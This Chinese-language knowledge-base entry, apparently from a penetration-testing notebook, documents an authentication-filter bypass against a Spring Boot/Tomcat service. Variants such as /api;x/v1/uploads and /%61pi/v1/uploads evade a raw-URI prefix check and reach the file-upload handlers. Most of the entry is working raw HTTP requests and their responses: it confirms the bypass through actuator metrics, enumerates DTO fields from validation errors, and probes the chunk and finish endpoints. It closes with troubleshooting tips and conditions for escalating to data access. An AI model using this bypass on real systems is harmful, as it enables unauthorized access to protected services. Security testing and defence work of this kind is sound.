# Spring 设备认证过滤器首段变形绕过 → 未认证触达 /api/v1 上传 handler（DTO 契约泄露）

> 实测靶标：`<TARGET>`（Spring Boot + Spring MVC + Tomcat，Cloudflare 前置，统一 JSON 信封 `{"code":int,"message":str,"data":any}`）。
> 本条只记录「非 admin 前缀 /api/v1 上的设备过滤器单绕过 + 文件上传面」，机制同源说明见 KB 969 / 941。

## 一句话原理

设备认证过滤器在 `DispatcherServlet` 之前运行，用**原始 requestURI** 做 `/api/v1` 前缀匹配；Tomcat 随后才做矩阵参数剥离与百分号解码，把路径归一化成 `/api/v1/uploads` 再映射到控制器：

```
OPTIONS /api;x/v1/uploads
  ├─ 设备过滤器：raw = "/api;x/v1/uploads" → 不命中 "/api/v1/**" → 放行
  └─ Tomcat 剥离 ";x" → "/api/v1/uploads" → UploadController 映射

OPTIONS /%61pi/v1/uploads
  ├─ 设备过滤器：raw = "/%61pi/v1/uploads" → 不命中 → 放行
  └─ Tomcat 解码 → "/api/v1/uploads" → UploadController 映射
```

三条等效首段变形（本靶均实测有效）：

```
/api;x/v1/uploads
/api;/v1/uploads
/%61pi/v1/uploads
```

## 与既有条目的关系（避免重复投入）

| 条目 | 绕过对象 | 利用面 |
|---|---|---|
| KB 969 `/api;x/admin/**` | admin 认证过滤器 **+** 设备过滤器 | 后台管理接口 |
| KB 941 `/%61pi/admin/**` | 仅 admin 认证过滤器 | 后台管理接口 |
| **本条** | **仅设备认证过滤器（/api/v1 前缀）** | **文件上传：/api/v1/uploads、/uploads/{id}/chunks、/finish** |

机制是同一类（Tomcat 归一化 vs 过滤器 raw 前缀匹配），但入口与判据不同；打同类站点时机制说明直接复用 969/941，本条补上传面清单 + actuator COUNT 定量判据。

## 适用前提（缺一不可）

- Spring Boot + **Spring MVC + Tomcat**（WebFlux / Reactor Netty 行为不同）；
- 设备/身份过滤器用 **raw requestURI 前缀匹配**（`startsWith("/api/v1")`、`antMatcher("/api/v1/**")`、`PathPattern`）；
- 前置 nginx / CDN 不做 URI 归一化、不拒绝分号；
- 客户端**不**做路径归一化/解码；
- 明确目标：只能击穿过滤器层，控制器内的 `@PreAuthorize`、`SecurityContext` / 设备上下文取值仍生效。

## 复现步骤

所有请求：`curl --path-as-is --noproxy '*'`（Windows 用 `curl.exe`），或 python `http.client` 直发原始 request line。

### 0) 阴性对照：canonical 路径被设备过滤器拦

```http
OPTIONS /api/v1/uploads HTTP/1.1
Host: <TARGET>
Connection: close
```

```http
HTTP/1.1 401 Unauthorized
{"code":40101,"message":"device id required","data":null}
```

POST 同 URL（完整 DTO、带 Content-Type）同样 401 `40101`。

### 1) 正控：只改首段，三种变形均直达 Spring 映射

```http
OPTIONS /api;x/v1/uploads HTTP/1.1
Host: <TARGET>
Connection: close
```

```http
HTTP/1.1 200 OK
Allow: POST,OPTIONS
```

`/api;/v1/uploads`、`/%61pi/v1/uploads` 回显一致（200 + `Allow: POST,OPTIONS`）。无任何身份头。

### 2) 进 handler：空体 POST 触发 @Valid，泄露 DTO 字段契约

```http
POST /api;x/v1/uploads HTTP/1.1
Host: <TARGET>
Content-Type: application/json
Connection: close

{}
```

```http
HTTP/1.1 400 Bad Request
{"code":40001,"message":"validation failed","data":{"fileSize":"must not be null","fileName":"must not be blank"}}
```

判读：`@Valid` 在控制器方法参数上执行，说明请求已进入 handler 方法体 —— 认证过滤器已被完全跳过。
类型/范围注解可继续探：`{"fileName":"probe.txt","fileSize":0}` → `400 40001 "must be greater than 0"`。

### 3) 定量确认：actuator COUNT 精确 +1（排除 405 / OPTIONS 假阳性）

```http
GET /actuator/metrics/http.server.requests?tag=uri:/api/v1/uploads HTTP/1.1
Host: <TARGET>
Accept: application/json
```

记下 `measurements[COUNT]`，发一次第 2 步请求，再取一次。

```json
{"measurements":[{"statistic":"COUNT","value":583.0}]}
```

本靶 582.0 → 583.0（`/api;/` → 584、`/%61pi/` → 585）。
**关键点**：actuator 的 `uri` 标签是 handler 映射模板（`/api/v1/uploads`），不是原始变形路径，因此三种前缀都汇总到同一标签；COUNT 增加即证明进了 handler，而不是被 405/OPTIONS 默认处理挡在 Servlet 外。

### 4) handler 内异常定性

```http
POST /api;x/v1/uploads HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"fileName":"zzz-probe-1.txt","fileSize":5}
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

```http
GET /actuator/metrics/http.server.requests?tag=uri:/api/v1/uploads&tag=exception:NullPointerException HTTP/1.1
Host: <TARGET>
```

```json
{"availableTags":[
  {"tag":"method","values":["POST"]},
  {"tag":"error","values":["NullPointerException"]},
  {"tag":"status","values":["500"]}],
 "measurements":[{"statistic":"COUNT","value":1.0}]}
```

判读：500 来自 handler 内取空设备/安全上下文时的 NPE，**不是** 405 假阳性；且发生在 uploadId 生成与持久化之前。

### 5) 同族接口一并测绘

```http
POST /api;x/v1/uploads/<uploadId>/chunks?chunkIndex=0 HTTP/1.1
Host: <TARGET>
Content-Type: application/octet-stream

HELLO
```

- 缺 `chunkIndex` → `400 40001 "Required request parameter 'chunkIndex' for method parameter type int is not present"`（契约泄露）
- 带上 `chunkIndex` → `500 {"code":50000}`（空设备上下文 NPE），uri:`/api/v1/uploads/{uploadId}/chunks` COUNT +1
- `/api/v1/finish`（收尾接口）同法可达，同样恒 500 NPE

即使填入一个来自匿名 v2 会话的真实 uploadId，仍然 500 NPE —— 阻断点在设备/安全上下文，不在 uploadId 是否存在。

## 判据速查

| 响应 | 含义 |
|---|---|
| 401 `{"code":40101,"message":"device id required"}` | canonical 被设备过滤器拦住（阴性对照必须成立） |
| 200 + `Allow: POST,OPTIONS` | 已绕过过滤器，Spring 映射可达（尚未进 handler 方法体） |
| 400 `{"code":40001,"message":"validation failed","data":{字段:"..."}}` | **已进 handler**，@Valid 先执行；可直接枚举 DTO 契约 |
| 500 `{"code":50000}` + actuator `exception:NullPointerException` | 已进 handler，空设备/安全上下文 NPE，通常发生在写入之前 |
| 404 | 路由不存在或该前缀被前置层改写 |
| 401 变形后仍 `40101` | 过滤器按解码/归一化路径匹配，此路不通 |

## 影响边界（本条实测止步处）

零凭据取得的是：**认证过滤器失效 + DTO 校验契约泄露 + 未授权触达受保护的上传/分块/收尾接口**。

未取得：
- 任何 `uploadId`（NPE 发生在生成之前）
- 任何落盘 / 文件写入
- 任何业务数据读取

**升级条件**：同族任一 v1 handler 若不引用 `SecurityContext` / 设备上下文（本靶已有零注解 handler 先例），同一绕过即可从「触达 + 契约泄露」升级为「未授权数据访问」，届时应改判为 unauthorized / high 并补 200 数据回显现证。

## 失败时的常见原因

1. **客户端归一化**：curl 不加 `--path-as-is`、或用 requests/urllib3（会自动处理 `;`/`%xx`）→ 假阴性。必须核对 request line 原样发出。
2. **前置层归一化**：nginx `merge_slashes on`、CDN URI normalize 会在 Tomcat 之前改写或直接 400。看 `Server:` 头与 400 页归属判断拦截方。
3. **分号位置错**：有效形态是挂在被比较首段末尾 `/api;x/v1/...`；`/api/v1/;x/...`、段尾分号多被 `StrictHttpFirewall` 直接 400。
4. **过滤器按解码后路径匹配**：三条变形仍 401 `40101` → 方向错误，转去打凭据/签名。
5. **把 404 当绕过**：401 变 404 只是路由没匹配上，控制器未执行。
6. **把 400 当写入成功**：@Valid 通过后仍可能因空身份 NPE 500，不落盘、不返回 uploadId。必须回读文件/查询记录才算写入。
7. **代理 / TUN / fake-IP**：curl 加 `--noproxy '*'`，python 用 `http.client` 或 `trust_env=False`，否则拿到的是本地代理响应。